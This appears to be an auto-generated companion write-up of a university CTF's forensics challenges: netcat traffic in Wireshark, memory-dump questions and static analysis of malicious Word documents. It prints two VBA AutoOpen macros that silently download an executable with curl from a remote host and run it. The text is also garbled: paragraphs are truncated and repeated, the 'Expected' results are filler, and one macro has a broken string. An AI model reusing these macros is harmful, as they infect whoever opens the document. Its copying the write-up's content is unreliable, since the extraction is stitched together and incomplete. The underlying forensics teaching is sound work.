# ShehacksKE Intervarsity CTF - KCA

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-A011C105298CD76F`
> Repository: url/05t3-github-io-acbbab9105
> Original path: https://05t3.github.io/posts/SheHacksInterUniCTF/
> Source: https://05t3.github.io/posts/SheHacksInterUniCTF/
> License: not stated
> Validation: unverified
> Verification: imported
> Category: forensics

**Category:** `forensics`
**Subcategory:** `memory_forensics`
**Platform:** SheHacksInterUniCTF.html
**Difficulty:** 

## Description

I used two machines to create this challenge, Kali & Ubuntu Server. Both machines should have netcat installed. sudo apt install netcat Before tinkering around with nc, i spin up wireshark and begun to intercept traffic. On my ubuntu server, i run: nc -l -p 80 On my Kali Linux, i run: nc 80 https://user-images.githubusercontent.com/58165365/180068736-dba66493-c481-401b-9d23-a5186bf39c45.png Upon getting a connection, i started to simulate a chat conversation. How you’d get the conversation on wireshark was simple. Looking at the first packet, we see one host communicating to another on port 80. You’d probably think, “ah …why not filter for http traffic” as this port is used by HTTP. Well if you go ahead and do that, you wont get anything😅. Right-clicking on the first packet and following the TCP stream would reveal the convo. https://user-images.githubusercontent.com/58165365/179371061-1

## Concept

For starters, I’ll be showing you how to perform simple static analysis using an online digital forensics tool. IRIS-H Digital Forensics is a good site to do a quick and indepth analysis on: Microsoft Office Documents ( Word, Excel and PowerPoint). The service will recognize and process documents stored in OLE, OOXML and OPC formats.Shell Link Binary File Format. (.lnk)Rich Text Format. How does the site work? Once a file submission is uploaded and accepted, IRIS-H dissects the submitted file into individual file components and performs static analysis of each of the components, which involves sequential reading, extraction and enrichment of components’ binary data. The enrichment process ad

## Objective

Reproduce the documented solution for ShehacksKE Intervarsity CTF - KCA and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Memory Forensics Challenge
- Memory 5
- Automated Analysis
- Automated Analysis (command 2)

## Tools

curl, netcat, python, strings, file, exiftool, volatility, wireshark, dig

## Phases

### analysis: Memory Forensics Challenge

Memory Forensics Questions

### analysis: Memory 5

_The SOC picked up and Odd POST request which they believe was used to exfiltrate data, can you retrieve it?_ Flag Format: <REDACTED_FLAG> Points to allocate: 500 So, what is a memory dump? Simply put, a memory dump (also known as a core dump or system dump) is a snapshot capture of computer memory data from a specific instant. A memory dump can contain valuable forensics data about the state of the system before an incident such as a crash or security compromise. Memory forensics can provi

### analysis: Automated Analysis

For starters, I’ll be showing you how to perform simple static analysis using an online digital forensics tool. IRIS-H Digital Forensics is a good site to do a quick and indepth analysis on: Microsoft Office Documents ( Word, Excel and PowerPoint). The service will recognize and process documents stored in OLE, OOXML and OPC formats.Shell Link Binary File Format. (.lnk)Rich Text Format. How does the site work? Once a file submission is uploaded and accepted, IRIS-H dissects the submitted file in

Documented artifact:
Attribute VB_Name = "NewMacros"
Sub AutoOpen()
    notepad
End Sub
Sub notepad()
    Dim strProgramName As String
    Dim strArgument As String
    Set doc = ActiveDocument
    strProgramName = doc.BuiltInDocumentProperties("Subject").Value
    strArgument = "/c curl -s http://{target_ip}:443/notepad.exe --output %temp%\notepad.exe && %temp%\notepad.exe"
    Call Shell("""" & strProgramName & """ """ & strArgument & """", vbHideFocus)
End Sub

**Expected:** showing you how to perform simple static analysis using an online digital forensics tool.

### analysis: Automated Analysis (command 2)

For starters, I’ll be showing you how to perform simple static analysis using an online digital forensics tool. IRIS-H Digital Forensics is a good site to do a quick and indepth analysis on: Microsoft Office Documents ( Word, Excel and PowerPoint). The service will recognize and process documents stored in OLE, OOXML and OPC formats.Shell Link Binary File Format. (.lnk)Rich Text Format. How does the site work? Once a file submission is uploaded and accepted, IRIS-H dissects the submitted file in

Documented artifact:
Sub AutoOpen()
    chapel
End Sub
Sub chapel()
    Dim strProgramName As String
    Dim strArgument As String
    Set doc = ActiveDocument
    strProgramName = doc.BuiltInDocumentProperties("Subject").Value
    strArgument = "/c curl -s http://:8443/oste.exe --output %temp%\oste.exe && %temp%\oste.exe
    Call Shell("""" & strProgramName & """ """ & strArgument & """", vbHideFocus)
End Sub

**Expected:** showing you how to perform simple static analysis using an online digital forensics tool.

## Source

- Repository: `url/05t3-github-io-acbbab9105`
- Path: `https://05t3.github.io/posts/SheHacksInterUniCTF/`
- Commit: ``
- URL: https://05t3.github.io/posts/SheHacksInterUniCTF/

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
